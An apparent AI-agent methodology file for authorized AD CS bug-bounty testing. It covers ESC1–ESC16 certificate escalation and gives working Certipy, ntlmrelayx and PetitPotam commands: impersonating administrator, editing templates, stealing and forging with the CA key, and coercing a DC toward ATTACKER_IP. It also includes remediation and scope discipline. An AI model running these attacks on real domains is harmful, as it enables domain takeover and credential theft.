---
technology: "Active Directory Certificate Services (AD CS)"
kind: bug-bounty-methodology
audience: ai-agent
family: directory-services
version: "1.1"
source: "corpus-mined field methodology v1.0; v1.1 enrichment supplements web-verified against primary advisories (2026-12-03)"
last-refresh: "2026-12-03"
provenance: "corpus-mined (29 writeups across the ESC-class, relay, and native-enrollment families) + upstream-verified: SpecterOps 'Certified Pre-Owned' v1.0.1 PDF (ESC1-ESC8 condition sets quoted from the paper text), Certipy README v5.x (ESC1-ESC17), Microsoft KB5005413 (EPA/NTLM mitigation), PetitPotam README (MS-EFSRC coercion, CVE-2021-36942). ESC9+ named only as post-paper classes per Certipy README — definitions not restated from memory. Lab-safe placeholders. Verified 2026-11-12. | v1.1 enrichment (2026-12-03): deepened each phase with expected outputs, decision points, and evidence-capture steps; added a payout-weighted triage, VULNERABLE/SECURE template+CA config pairs, a post-paper ESC9-ESC16 condition section, scope/noise discipline, a verified CVE quick table (current-year weighted), a falsifiable-claims closeout, and a References trail. Web-verified against: SpecterOps Certify wiki (ESC1-ESC16 escalation techniques + strong-mapping note); TrustedSec 'EKUwu' + CVE-2024-49019 (ESC15, v1-template application-policy injection); SpecterOps ESC13 (msDS-OIDToGroupLink) and ESC14 (weak explicit mapping) blog posts; Compass Security / Certify wiki ESC11 (MS-ICPR RPC relay, IF_ENFORCEENCRYPTICERTREQUEST); Microsoft KB5014754 (strong certificate mapping, szOID_NTDS_CA_SECURITY_EXT, full enforcement from February 2025); ifcr/HackTheBox on Certifried CVE-2022-26923; and the MSRC/encryptionconsulting 2026 AD CS advisory round-up (CVE-2026-54121 'Certighost' improper-authorization EoP, public PoC July 2026). All ESC9+ conditions below are from those named sources, not memory. One command correction: the Phase 2 (ESC3) on-behalf-of request was updated from `-key <agent.pfx> -upn <victim>` to the correct Certipy on-behalf-of form `-pfx <agent.pfx> -on-behalf-of 'DOMAIN\\victim'` (verify against `certipy req -h` on the deployed build, as 4.x→5.x flag names shift)."
---

# AD CS bug bounty methodology

Target model: EXAMPLE.COM, CA `example-CA` on ca01.example.com (198.51.100.20),
DC dc01.example.com (198.51.100.10). Foothold: any authenticated domain user (or
an ACL write — see [[ad-acl]]). Companion overview: [[ad-cs|AD CS]]. Cross-units:
ESC8 relay tooling in [[ntlm]]; template/CA objects are enumerated via the LDAP
surface in [[ldap-ad]].

**Authorization and scope.** Everything here assumes written authorization and an
in-scope AD estate. The AD CS primitives are *state-changing by nature* — issuing a
certificate writes to the CA database, coercion (PetitPotam/PrinterBug) forces a
production DC to authenticate to you, backing up the CA key extracts the domain's
root of trust, and ESC4 rewrites a live template. None of these are passive scans.
Gate each behind explicit permission, do one request not a volley, and keep the
cleanup plan (revoke issued certs, restore edited templates) ready *before* you act.
The single most load-bearing fact of this whole surface: **a certificate that
authenticates as a principal IS that principal, often past password resets and for
the life of the cert** — which is exactly why over-issuance is not a harmless probe.

### Where the money is (payout priority)

Work the condition table below in payout order, not numeric order. On a fresh target
with only a low-priv domain user, these are the rows that convert to domain compromise
fastest:

| Priority | Class | Why it pays | Precondition you need | Typical severity |
|---|---|---|---|---|
| 1 | ESC1 | One request → cert as Domain Admin; default-looking templates hit it | enroll right on a SAN-in-CSR + auth-EKU template | Critical |
| 2 | ESC8 / ESC11 | Coerce a DC → relay → DC/forest cert → DCSync | network position + HTTP (ESC8) or unsigned RPC (ESC11) web/CA endpoint | Critical |
| 3 | ESC6 | SAN honored on *any* template incl. default `User`; no template edit | the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag already set | Critical |
| 4 | ESC7 | ManageCA flips ESC6 remotely, or ManageCertificates self-approves | the CA right (often from an [[ad-acl]] win) | Critical |
| 5 | ESC4 | Write on a template → flip it to ESC1, then enroll | write/GenericAll on a template object | Critical |
| 6 | ESC3 | Enrollment-agent cert → enroll on behalf of Domain Admin | enroll on a Request-Agent-EKU template | High–Critical |
| 7 | ESC9/ESC10 | Weak/absent cert mapping lets a UPN swap impersonate | write over a victim account + weak binding policy | High |
| 8 | ESC13 | Enroll a template whose issuance policy is group-linked → inherit that group | enroll on an OID-group-linked template | High |
| 9 | ESC15 (EKUwu) | Inject client-auth application policy into a v1 template (CVE-2024-49019) | enroll on an unpatched-CA v1 SuppliesSubject template | High |
| 10 | ESC2 | Any-Purpose/SubCA cert usable broadly, even to mint more | enroll on an Any-Purpose/no-EKU template | High |
| 11 | ESC5 | Control of a PKI container/NTAuth object → trust a rogue CA | ACL on `NTAuthCertificates`/Enrollment Services/CA computer obj | Critical |

Rule of thumb for triage: `certipy find -vulnerable` names the class for you; the
work is confirming the *right* (can my low-priv principal actually enroll?) and the
*mapping* (will the resulting cert actually log on under today's strong-mapping
enforcement — see Phase 6). A template flagged ESC1 that you cannot enroll in, or a
cert that strong mapping rejects, is not yet a finding.

## Triage table

| Class | Object | Core condition (paper-verified) | Min priv |
|---|---|---|---|
| ESC1 | template | enroll + no approval/signatures + auth EKU + ENROLLEE_SUPPLIES_SUBJECT (SAN in CSR) | enroll right |
| ESC2 | template | same but Any Purpose / no EKU | enroll right |
| ESC3 | 2 templates | Certificate Request Agent EKU + a second template allowing "enroll on behalf" | enroll on 1st |
| ESC4 | template ACL | write control of a template object → flip it to ESC1 | write on template |
| ESC5 | PKI container ACL | control of CA computer obj / NTAuthCertificates / Public Key Services subtree | the ACL win |
| ESC6 | CA flag | EDITF_ATTRIBUTESUBJECTALTNAME2 → SAN honored in any template (default User incl.) | enroll (flag pre-set) |
| ESC7 | CA ACL | ManageCA (config/SAN flag) or ManageCertificates (approve pending) | the CA right |
| ESC8 | HTTP endpoint | web enrollment over HTTP + NTLM → relay target | network position |

Phase order: 0 find → 1 pick class → 2 request/relay → 3 authenticate → 4 (ACL
classes) repair-template considerations.

## Phase 0 — Enumerate (certipy and raw LDAP)

**Precondition:** one authenticated domain principal (user or machine account) and
LDAP/445 reach to a DC. No elevated right is required to *read* the PKI objects —
templates, CA ACLs, and enrollment rights are world-readable AD objects, which is why
the enumeration below is low-risk and near-deterministic.

```bash
certipy find -u user@EXAMPLE.COM -p 'Password123!' -dc-ip 198.51.100.10 -vulnerable \
  -stdout            # or -old-bloodhound / -json; the standard opener in nearly every domain engagement
```

Expected output — read these lines first:

```text
Certificate Authorities
  0
    CA Name   : example-CA
    DNS Name  : ca01.example.com
    Web Enrollment : http://ca01.example.com/certsrv  (ESC8 tell if HTTP + NTLM)
    ...
[!] Vulnerabilities
    ESC1 : 'EXAMPLE.COM\\Domain Users' can enroll, enrollee supplies subject and
           template allows client authentication
```

Each `ESCn :` line is the class, the principal that can abuse it, and the reason in
one string — that *is* the finding candidate. Capture the full `certipy find` output
(or the saved JSON/BloodHound ZIP) as your primary evidence artifact: it is the
authoritative, timestamped record of the misconfiguration as it stood. Note two early
decision points: (1) if the ESC-line principal is a group your low-priv user is *not*
in, the class is real but not yet abusable *by you* — record it, keep moving; (2) the
`Web Enrollment` / `Enforce Encryption for Requests: Disabled` lines pre-stage ESC8
and ESC11 respectively (Phase 5). The same data raw (when certipy is blocked; all via
[[ldap-ad]] basics):

```bash
# CA objects: CN=Enrollment Services,CN=Public Key Services,CN=Configuration,DC=example,DC=com
#   → dNSHostName of the CA, certificate templates it issues (certificatesTemplate list)
# templates: CN=Certificate Templates,CN=Public Key Services,CN=Configuration,…
ldapsearch -x -H ldap://198.51.100.10 -D 'user@example.com' -w 'Password123!' \
  -b 'CN=Certificate Templates,CN=Public Key Services,CN=Configuration,DC=example,DC=com' \
  '(objectClass=pKICertificateTemplate)' cn pKIExtendedKeyUsage msPKI-Certificate-Name-Flag \
  msPKI-Enrollment-Flag nTSecurityDescriptor
# name-flag 1 (0x1) = CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT → SAN-in-CSR (ESC1 half)
# EKU OIDs that authenticate: 1.3.6.1.5.5.7.3.2 client auth · 1.3.6.1.5.2.3.4 PKINIT
#   1.3.6.1.4.1.311.20.2.2 smart-card logon · 2.5.29.37.0 any purpose · none = SubCA (ESC2)
```

Also confirm ESC8 surface: `http://198.51.100.20/certsrv/` answering (one
observed engagement used `/certsrv` + `/certenroll` web dirs as the tell).

## Phase 1 — ESC1/ESC2: request a cert as someone else

**Precondition:** a template `certipy find` flagged ESC1/ESC2 *and* an enroll right
your principal actually holds. Confirm the enroll right before spending a request —
the `nTSecurityDescriptor` must grant Enroll (or Certificate-Enrollment extended
right `0e10c968-78fb-11d2-90d4-00c04f79dc55`) to a group you are in.

```bash
certipy req -u user@EXAMPLE.COM -p 'Password123!' -ca example-CA \
  -template VulnTemplate -upn administrator@example.com -dc-ip 198.51.100.10
#  -upn (or -dns for machine targets) sets the SAN — allowed because the template
#  carries CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT (paper: ESC1 5th condition)
#  ESC2 variant: no -upn needed; the Any-Purpose/SubCA cert itself is the win
# three observed chains hit ESC1; the certreq.exe -submit -config equivalent:
```

Expected output and decision points:

```text
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@example.com'
[*] Saved certificate and private key to 'administrator.pfx'
```

- **`Saved … administrator.pfx`** → proceed to Phase 6 to turn the PFX into a TGT/hash.
- **`Certificate request is pending approval` / request ID returned** → manager
  approval (`CT_FLAG_PEND_ALL_REQUESTS`) is on; this template is not ESC1. Pivot to
  ESC7 `ManageCertificates` (self-approve, Phase 4) or a different template.
- **`Access denied` / enroll failure** → the Enroll ACE isn't yours after all; recheck
  the template's security descriptor, don't retry blindly.
- **Cert issued but Phase 6 PKINIT later fails with a mapping error** → the SAN was
  honored but strong mapping rejected it; this is the ESC9/ESC10 fork (Phase 6).

Windows-native form: `certreq.exe -submit -config ca01.example.com\example-CA -attrib "CertificateTemplate:VulnTemplate&SAN:administrator@example.com" request.csr`.

**VULNERABLE vs SECURE template (the attribute-level diff you are hunting).** AD CS
has no code-level failure mode — the "code pair" here is template configuration. The
vulnerable shape is the four ESC1 conditions aligned on one object:

```text
# VULNERABLE template — all four ESC1 conditions present
msPKI-Certificate-Name-Flag : 0x1  (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT  → requester sets SAN)
msPKI-Enrollment-Flag       : 0x0  (no CT_FLAG_PEND_ALL_REQUESTS       → no manager approval)
msPKI-RA-Signature          : 0    (no authorized/RA signatures required)
pKIExtendedKeyUsage         : 1.3.6.1.5.5.7.3.2  (Client Authentication → cert can log on)
nTSecurityDescriptor        : Enroll granted to 'Domain Users' / 'Authenticated Users'

# SECURE template — any ONE of these breaks the chain
msPKI-Certificate-Name-Flag : 0x0  (subject built from AD, SAN NOT requester-supplied)
msPKI-Enrollment-Flag       : CT_FLAG_PEND_ALL_REQUESTS set (manager approval required)
msPKI-RA-Signature          : >=1   (enrollment-agent co-signature required)
pKIExtendedKeyUsage         : scoped to a non-auth EKU, or Enroll restricted to a narrow group
```

The same read on Windows is `certutil -v -dstemplate VulnTemplate` (look for
`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` under `msPKI-Certificate-Name-Flag`). ESC2 is the
identical object with `pKIExtendedKeyUsage` = `2.5.29.37.0` (Any Purpose) or empty
(SubCA) instead of a specific auth EKU — the cert is then usable for anything,
including signing further certificates.

**Evidence to capture:** the vulnerable template attributes (certipy JSON or the
`certutil -v -dstemplate` dump), the successful `certipy req` transcript showing the
SAN you set, and the PFX's subject/SAN (`certipy ... -pfx administrator.pfx` or
`openssl pkcs12`). Do not authenticate-and-act beyond proving the identity; one issued
cert per finding, and note the serial so it can be revoked in cleanup.

## Phase 2 — ESC3: enrollment-agent chain

Two-template attack (paper-verified conditions): (1) enroll in a template with
Certificate Request Agent EKU `1.3.6.1.4.1.311.20.2.1`; (2) use that cert to
co-sign a CSR for a victim against a template whose Application Policy Issuance
Requirements accept the Request Agent EKU, with agent restrictions not implemented
on the CA.

```bash
certipy req -u user@EXAMPLE.COM -p 'Password123!' -ca example-CA -template EnrollAgent
certipy req -u user@EXAMPLE.COM -pfx enrollment-agent.pfx -ca example-CA \
  -template UserVPN -on-behalf-of 'EXAMPLE\administrator'   # on-behalf-of request
# two observed ESC3 chains, one as an enrollment-agent pivot
```

Note the mechanics: step 1 yields an enrollment-agent PFX (the Request-Agent EKU
`1.3.6.1.4.1.311.20.2.1`); step 2 uses that PFX to co-sign a request for the victim
against the second template (`-on-behalf-of DOMAIN\\user`). Decision points:

- **Step 2 returns `administrator.pfx`** → success; go to Phase 6.
- **`Could not request certificate … Issuance Policy`/signature-count error** → the
  second template's Application-Policy Issuance Requirements don't accept the Request
  Agent EKU, or require more signatures; this template isn't the ESC3 pair.
- **`Access denied` on step 1** → you cannot enroll the agent template; ESC3 is off
  the table from this principal.

If the CA *does* implement enrollment-agent restrictions (which name specific agents
and templates), the on-behalf-of request for a privileged victim is rejected — that
restriction is exactly the SECURE state. **Evidence:** both request transcripts and
the agent PFX's EKU, plus the final impersonation proof in Phase 6.

## Phase 3 — ESC4/ESC5: write your own misconfiguration

Template or PKI-object control (from [[ad-acl]] findings) is converted to ESC1 by
editing the object, then requesting normally:

**This phase is state-changing and must be reversed.** ESC4 *rewrites a production
template* to make it vulnerable, enrolls, then restores it. Save the original config
first and restore it the moment you have proof — a template left in the ESC1 state is
a live domain-compromise primitive you created. Treat the save/restore as mandatory,
not optional, and record both JSON blobs as evidence of exactly what you changed.

```bash
# 1. SAVE the current config BEFORE touching anything (this is your rollback)
certipy template -u user@EXAMPLE.COM -p 'Password123!' -dc-ip 198.51.100.10 \
  -template SafeTemplate -save-old        # writes SafeTemplate.json — keep this
# 2. rewrite the template to ESC1-vulnerable defaults (enrollee-supplied SAN +
#    client-auth EKU + broad enroll)
certipy template -u user@EXAMPLE.COM -p 'Password123!' -dc-ip 198.51.100.10 \
  -template SafeTemplate -write-default-configuration
# 3. enroll as the victim while the window is open
certipy req -u user@EXAMPLE.COM -p 'Password123!' -ca example-CA -template SafeTemplate \
  -upn administrator@example.com
# 4. RESTORE immediately from the saved JSON
certipy template -u user@EXAMPLE.COM -p 'Password123!' -dc-ip 198.51.100.10 \
  -template SafeTemplate -configuration SafeTemplate.json
# observed forms: Cert Publishers → ESC4; direct ESC4; GenericAll → ESC4/ESC1
```

(Certipy's exact flag names for save/restore have shifted across 4.x→5.x — verify with
`certipy template -h` on your build; the *sequence* save → modify → enroll → restore is
the invariant.) The window between steps 2 and 4 should be seconds, and single-request.
**Evidence:** the pre-change JSON, the write transcript, the one issued cert, and the
post-restore JSON proving you returned the template to its original state.

ESC5 is the same move on the container/NTAuthCertificates side — control of
`NTAuthCertificates` or the Enrollment Services container can make an
attacker-controlled CA a trusted logon issuer (paper: "compromise the PKI system").

## Phase 4 — ESC6/ESC7: CA-side flags and rights

```bash
# ESC6 pre-set: SAN honored on ANY enrollable template (incl. default User) — no write needed
certipy req -u user@EXAMPLE.COM -p 'Password123!' -ca example-CA -template User \
  -upn administrator@example.com            # paper: -attrib "SAN:" mechanism; flag does the rest

# ESC7 ManageCA/ManageCertificates (verified flag set):
certipy ca -u user@EXAMPLE.COM -p 'Password123!' -target ca01.example.com \
  -config 'ca01.example.com\\example-CA' -backup      # steals CA cert + private key → forge below
certipy ca -ca example-CA -issue-request <id>         # approve a stuck (manager-approval) request
certipy forge -ca-pfx example-CA.pfx -subject user -crl 'http://example.com/a.crl'
#   → signs certs for ANY identity offline from the stolen CA key (golden certificate)
# two observed ESC7 chains, one via policy manipulation
```

PSPKI's `Get-CertificationAuthority | Get-CertificationAuthorityAcl` is the paper's
ESC7 enumeration form (Windows side).

**VULNERABLE vs SECURE CA flags (ESC6 + ESC11).** The CA's policy and interface flags
are the config "code pair" for this phase — readable with `certutil -getreg`:

```text
# VULNERABLE CA
policy\EditFlags : ...EDITF_ATTRIBUTESUBJECTALTNAME2 set
   → the CA honors a requester-supplied SAN on ANY enrollable template (the ESC6 engine)
CA\InterfaceFlags : IF_ENFORCEENCRYPTICERTREQUEST NOT set
   → the MS-ICPR RPC enrollment interface accepts unprivacy connections (ESC11 relay target)

# SECURE CA
policy\EditFlags : EDITF_ATTRIBUTESUBJECTALTNAME2 CLEARED  (SAN comes from AD, not the CSR)
CA\InterfaceFlags : IF_ENFORCEENCRYPTICERTREQUEST set       (RPC requires RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
```

`certipy find` surfaces both as `ESC6`/`ESC11` lines; the ESC6 fix is
`certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2` + CA service
restart (the inverse of the attack — note it in remediation). ESC11's fix is
`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`; it was left off
in estates that still support Windows XP enrollment.

**The CA backup is extraction of the domain's root of trust — gate it explicitly.**
`certipy ca -backup` pulls the CA certificate *and private key* off the host. With
that key, `certipy forge` mints a "golden certificate" for any identity offline,
forever, with no CA-side record — the most durable AD CS artifact there is. Do this
only under explicit written authorization for key extraction; for a bounty PoC,
proving the ManageCA right (the ability to flip the ESC6 flag or read the config) is
usually sufficient without exfiltrating the key. Expected `-backup` output ends with
`Saved certificate and private key to 'example-CA.pfx'`; its mere existence off-host
is the finding, so capture the transcript and stop.

**Evidence:** the `certipy find` ESC6/ESC7 lines, the `certutil -getreg` flag dump (or
`Get-CertificationAuthorityAcl` showing your ManageCA/ManageCertificates right), and —
if authorized — a single forged cert proving the key works, with its serial recorded.

## Phase 5 — ESC8: relay a victim into a certificate

Chain (field-standard, see [[ntlm]] for the relay unit's full method):

```bash
# 1. listener: relay into web enrollment, request a cert AS the coerced machine/user
impacket-ntlmrelayx -t http://198.51.100.20/certsrv/ -smb2support --http-port 80 \
  --template DomainController       # six observed relay chains; certsrv was the recurring relay target
# consolidated alternative (verified flags):
certipy relay -target 'http://ca01.example.com/' -template DomainController   # SMB listener on 445
# (PetitPotam or PrinterBug coerces:)
python3 PetitPotam.py ATTACKER_IP 198.51.100.10      # MS-EFSRC; needs no creds vs a DC
# 2. resulting .pfx authenticates as the victim — durable past the relay window
```

Paper-verified why it works: web enrollment defaults to HTTP + NTLM-only auth;
CES/CEP/NDES negotiate but allow NTLM downgrade, and HTTPS without channel
binding does not protect (EPA not enabled on IIS by default). Microsoft's
KB5005413 mitigation is exactly "enable EPA (Required) or disable NTLM on those
IIS apps" — its presence in an engagement report is the ESC8-fixed signal.

**Coercion forces a production DC to authenticate to you — authorize it first.**
PetitPotam (MS-EFSRC, CVE-2021-36942) and PrinterBug (MS-RPRN) compel a target machine
account to NTLM-authenticate to `ATTACKER_IP`. Against a DC this is the whole point
(a DC cert → DCSync via Phase 6), but it is an active, state-changing push on a
production domain controller, not a scan. Confirm it is in scope, fire it once at one
target, and stop once the relay catches an authentication.

VULNERABLE vs SECURE web-enrollment config (the IIS "code pair"):

```text
# VULNERABLE — /certsrv reachable over HTTP, NTLM accepted, EPA off (the AD CS default)
Protocol        : http://ca01.example.com/certsrv  (200 / 401 NTLM challenge)
Windows Auth    : NTLM enabled
Extended Protection (EPA) : Off

# SECURE (KB5005413) — any one of:
Extended Protection : Required   (channel binding defeats the relay)
Windows Auth    : NTLM disabled (Kerberos only)
Web enrollment  : disabled entirely, or HTTPS-only with EPA Required
```

Decision points on the relay:

- **`Authenticating against … as EXAMPLE/DC01$ SUCCEED` then `Saved … dc01.pfx`** →
  you hold a DC certificate; go to Phase 6 for the TGT/NT-hash and on to [[ntds]].
- **Relay connects but cert request fails with `pending`/`denied`** → the relayed
  identity cannot enroll the `-template` you chose; try `DomainController`,
  `Machine`, or (for a user coercion) `User`.
- **`certsrv` answers only over HTTPS and the handshake is rejected** → EPA is likely
  on; pivot to ESC11 (relay to the MS-ICPR RPC interface on 445, which the ESC8 web
  mitigations do not cover) if `IF_ENFORCEENCRYPTICERTREQUEST` is unset.

**ESC11 variant (same relay, RPC transport):** if the CA's RPC enrollment interface
does not enforce packet privacy, relay NTLM straight to it instead of the web endpoint
— `certipy relay -target 'rpc://ca01.example.com' -template DomainController`. This is
the row Phase 0 pre-staged as `Enforce Encryption for Requests: Disabled`.

**Evidence:** the coercion transcript (one target), the relay log showing the captured
account and issued cert, the resulting PFX, and the KB5005413/EPA state you observed
(the fix signal). Revoke the issued cert in cleanup where the program allows.

## Phase 6 — Authenticate with the cert

```bash
certipy auth -pfx administrator.pfx -dc-ip 198.51.100.10
#  → PKINIT: TGT as the SAN principal, and (paper) the victim's NT hash via PKINIT —
#    the relay/cert converts into a hash you can pass ([[ntlm]]) or a ticket ([[kerberos]])
# Schannel path (LDAPS/SMB signing scenarios): certipy auth -ldap-shell / pass-the-cert tooling
```

Expected output on success:

```text
[*] Using principal: administrator@example.com
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'administrator.ccache'
[*] Got hash for 'administrator@example.com': aad3b4...:31d6cfe0d16ae931b73c59d7e0c089c0
```

**Strong certificate mapping is the gate that decides whether a valid cert actually
logs on.** Microsoft's KB5014754 (the fix for Certifried / CVE-2022-26923 and
siblings) added the `szOID_NTDS_CA_SECURITY_EXT` SID extension to issued certs and the
`StrongCertificateBindingEnforcement` KDC policy. The timeline matters: a 2022–2024
Compatibility window still accepted weak (UPN/DNS-name) mappings, but **full
enforcement has been the default since February 2025** — so on a current estate a cert
whose SAN points at a privileged UPN but which lacks a matching strong binding is
*rejected* at PKINIT. Enforcement states to reason about:

| `StrongCertificateBindingEnforcement` | KDC behavior | Impact on your cert |
|---|---|---|
| 2 (Full — default since Feb 2025) | weak mappings denied | pure SAN-swap (ESC1/ESC9) may fail → need a strong path |
| 1 (Compatibility) | weak mappings logged but allowed | SAN swap still works |
| 0 (Disabled) | no enforcement | SAN swap works; this is itself the ESC10-case-1 misconfig |

Decision points:

- **PKINIT fails with `KDC_ERR_CLIENT_NAME_MISMATCH` / cert-mapping error** → strong
  mapping is enforced; your weak-mapped cert is the ESC9/ESC10 fork, not a dead end.
  If you have write over the victim account, the ESC9 play is to swap its UPN, enroll a
  `CT_FLAG_NO_SECURITY_EXTENSION` template (no SID extension → KDC falls back to the
  weak UPN mapping), then revert the UPN (see post-paper ESC9/ESC10 below).
- **Still blocked** → fall back to the Schannel path (`certipy auth -ldap-shell`,
  pass-the-cert) for LDAPS/SMB-signing scenarios, which maps differently.
- **Machine/DC SAN cert** (`-dns dc01.example.com`) → the identity is DCSync-capable;
  pivot to [[ntds]].

**Evidence:** the `.ccache`/TGT or recovered NT hash, and the single downstream action
that proves impersonation (e.g. one authenticated LDAP whoami or a scoped DCSync of a
canary account) — never bulk-dump the directory as "proof".

## Misconfig → ESC mapping (audit checklist)

| What you observed | Class | Move |
|---|---|---|
| enrollable template + name-flag 0x1 + auth EKU | ESC1 | req -upn |
| enrollable + Any Purpose/no EKU | ESC2 | req, use cert directly |
| Request-Agent EKU template enrollable | ESC3 | two-step req |
| write/GenericAll on a template object | ESC4 | template -save-old → ESC1 |
| write on Public Key Services subtree / NTAuth | ESC5 | object-control, e.g. rogue CA trust |
| CA runs with EDITF_ATTRIBUTESUBJECTALTNAME2 | ESC6 | req -upn on ANY template |
| ManageCA / ManageCertificates on CA | ESC7 | ca -config / approve |
| certsrv over HTTP | ESC8 | ntlmrelayx + coercion |

## Post-paper classes (ESC9–ESC16) — conditions and moves

These extend the 2021 paper and are flagged by current `certipy find`. Conditions
below are from the SpecterOps Certify wiki and the named ESC9/10/11/13/14/15 research
(see References), not re-derived from memory. They cluster into three families:
**certificate mapping** (ESC9, ESC10, ESC14 — all about the KB5014754 strong-mapping
gate from Phase 6), **relay** (ESC11), **policy/group abuse** (ESC13), and
**application-policy/flag injection** (ESC15, ESC16).

| Class | Core condition | Minimum privilege | Move |
|---|---|---|---|
| ESC9 | Template sets `CT_FLAG_NO_SECURITY_EXTENSION` (msPKI-Enrollment-Flag 0x80000) → issued cert omits the `szOID_NTDS_CA_SECURITY_EXT` SID extension; weak binding then permits a UPN-mapped impersonation | write (GenericWrite/WriteProperty) over a victim account + enroll on the no-SID template | swap victim `userPrincipalName` to the target UPN → enroll → revert UPN → auth |
| ESC10 (case 1) | KDC `StrongCertificateBindingEnforcement = 0` (Disabled) → weak UPN/DNS mappings accepted domain-wide | write over a victim account | UPN swap → enroll any auth template → auth, then revert |
| ESC10 (case 2) | Schannel `CertificateMappingMethods` includes the UPN bit (0x4) → weak mapping on Schannel (LDAPS/SMB) | write over a victim account | UPN swap → Schannel auth (pass-the-cert / `-ldap-shell`) |
| ESC11 | CA's MS-ICPR RPC interface lacks `IF_ENFORCEENCRYPTICERTREQUEST` → unprivacy RPC relay target | network position (relay) | coerce → `certipy relay -target rpc://ca …` (Phase 5) |
| ESC13 | Enrollable template whose issuance policy OID has `msDS-OIDToGroupLink` to an AD group → the cert grants that group's rights | enroll on the OID-group-linked template | plain enroll → auth; you inherit the linked group (groups are usually empty-membership privileged groups) |
| ESC14 | Weak **explicit** mapping: an `altSecurityIdentities` value on a target account uses a weak/forgeable form, or you can write that attribute | write on target `altSecurityIdentities`, or a pre-existing weak explicit map | populate/abuse the weak `altSecurityIdentities` → enroll+auth as the target |
| ESC15 (EKUwu, CVE-2024-49019) | Enrollable **schema v1** `SuppliesSubject` template on an **unpatched** CA (pre-Nov-2024): requester injects arbitrary Application Policies (e.g. Client Auth / Certificate Request Agent) the template never granted | enroll on any v1 SuppliesSubject template | `certipy req … -application-policies 'Client Authentication'` → cert authenticates despite the template's EKUs |
| ESC16 | CA has the SID security extension disabled **CA-wide** (the `szOID_NTDS_CA_SECURITY_EXT` OID in the CA's `DisableExtensionList`) → every issued cert omits the SID, enabling ESC9-style weak mapping on any template | enroll + a weak-binding estate | same UPN-swap play as ESC9, but no special template flag needed — the whole CA is affected |

Two cross-cutting notes. **ESC9/ESC10/ESC14/ESC16 all live or die on Phase 6's
enforcement state** — they are the answer to "my ESC1 cert was rejected by strong
mapping": they re-open weak mapping either by suppressing the SID extension (ESC9,
ESC16), downgrading the policy (ESC10), or using an explicit alt-identity map (ESC14).
**ESC15 is a live current-year technique, not CVE archaeology:** CVE-2024-49019
(TrustedSec's "EKUwu", patched Nov 2024) lets a requester add application policies to
v1 templates, so an "HTTP-only" v1 template becomes a logon cert on any CA that missed
the patch — check the CA's patch level, not just the template's declared EKUs.

Certipy ≥ 5.x detects most of these (`certipy find` ESC9/11/13/15/16 lines; ESC10 and
ESC14 lean on account-attribute review). Treat ESC12 (YubiHSM/CA-host shell) as an
engagement-specific hardware case, not a remote primitive.

## Tool map (prose)

Certipy (enumerate/request/ca/relay/auth — field's default), Impacket
ntlmrelayx (ESC8 endpoint), PetitPotam and Coercer-style tools (MS-EFSRC/MS-RPRN
coercion), certreq/certlm.msc (native Windows enrollment, field-observed), PSPKI
PowerShell (Get-CertificationAuthorityAcl — paper's ESC7 enum), Certify (C#-side
equivalent of certipy find). BloodHound ingest includes cert-template edges via
the same LDAP reads ([[ldap-ad]]). Locksmith (PowerShell) is the defender's
counterpart — it enumerates and can auto-remediate ESC1–ESC16, useful for reading
the hardened end-state in a remediation section.

## Known CVE quick table (verified)

AD CS escalation is overwhelmingly *misconfiguration* (the ESC classes), not patch
state — the techniques are the product. These are the CVEs that define a live
technique or gate one; older entries get a single line of context.

| CVE | Component | Problem (attacker view) | Fixed / mitigated |
|---|---|---|---|
| CVE-2024-49019 ("EKUwu", ESC15) | AD CS CA | Requester injects arbitrary Application Policies (Client Auth, Request Agent) into a **schema v1** SuppliesSubject template → a non-logon template mints a logon/agent cert. Patch the CA, not the template | Nov 2024 patch Tuesday |
| CVE-2026-54121 ("Certighost") | AD CS enrollment | Improper authorization (CWE-285) in the enrollment fallback: a low-priv domain account obtains a certificate naming a **domain controller** → DC impersonation. Network, any domain account; public PoC released July 2026 | Patched July 2026 (apply CA host updates) |
| CVE-2022-26923 ("Certifried") | AD CS + KDC | Low-priv user controls a computer's `dNSHostName`, enrolls a Machine/DC template → cert maps to a privileged machine. The reason KB5014754 strong mapping exists | May 2022; superseded by strong mapping |
| CVE-2021-36942 (PetitPotam) | MS-EFSRC (coercion) | Unauthenticated coercion of a machine (incl. DC) into NTLM auth → the ESC8/ESC11 relay trigger | KB5005413 (EPA/NTLM) + patch |
| KB5014754 (policy, not a CVE) | KDC / Schannel | Strong certificate mapping + `szOID_NTDS_CA_SECURITY_EXT` SID extension; **full enforcement default since Feb 2025**. Decides whether an ESC1/ESC9 cert actually logs on (Phase 6) | Enforced 2025 |

Current-year memory-safety AD CS CVEs exist (e.g. CVE-2026-62810 heap overflow →
local SYSTEM; CVE-2026-62818 use-after-free RCE) but are host-patching items, not
remote ESC techniques — note the CA's patch level in recon and move on. Audit the
*deployed* CA build, not an assumed one: a CA missing the Nov-2024 update is an ESC15
target regardless of template hygiene.

## Noise and scope discipline (what NOT to do at volume)

Every AD CS primitive touches production state — issuance writes CA-database rows,
coercion pushes a live DC, ESC4 edits a template, backup extracts the root key. Keep
it single-request and reversible:

- **Do not mass-enroll.** One cert per finding. A flood of issuance requests is both
  noisy (CA audit logs, event ID 4886/4887) and pointless — the first valid cert is
  the proof. Record each serial so cleanup can revoke it.
- **Coerce one target, once.** PetitPotam/PrinterBug against every machine in a range
  is a DoS-shaped action on production; coerce a single authorized target and stop at
  the first caught authentication.
- **Restore what you flip.** ESC4 template edits and ESC7 flag changes must be reverted
  the moment you have proof; save the original config first (Phase 3/4). A template or
  CA flag left in the vulnerable state is a backdoor you created.
- **Gate key extraction.** `certipy ca -backup` and `forge` pull/abuse the domain root
  of trust. For a bounty, proving the right (ManageCA, read-config) is usually enough;
  extract the key only under explicit written authorization.
- **Prove, don't pillage.** Once a cert authenticates as a Domain Admin, one scoped
  action (LDAP whoami, a single canary DCSync) proves impact. Do not bulk-dump NTDS or
  the directory as "evidence".
- **Clean up accounts/attributes.** ESC9/ESC10/ESC14 swap a victim's `userPrincipalName`
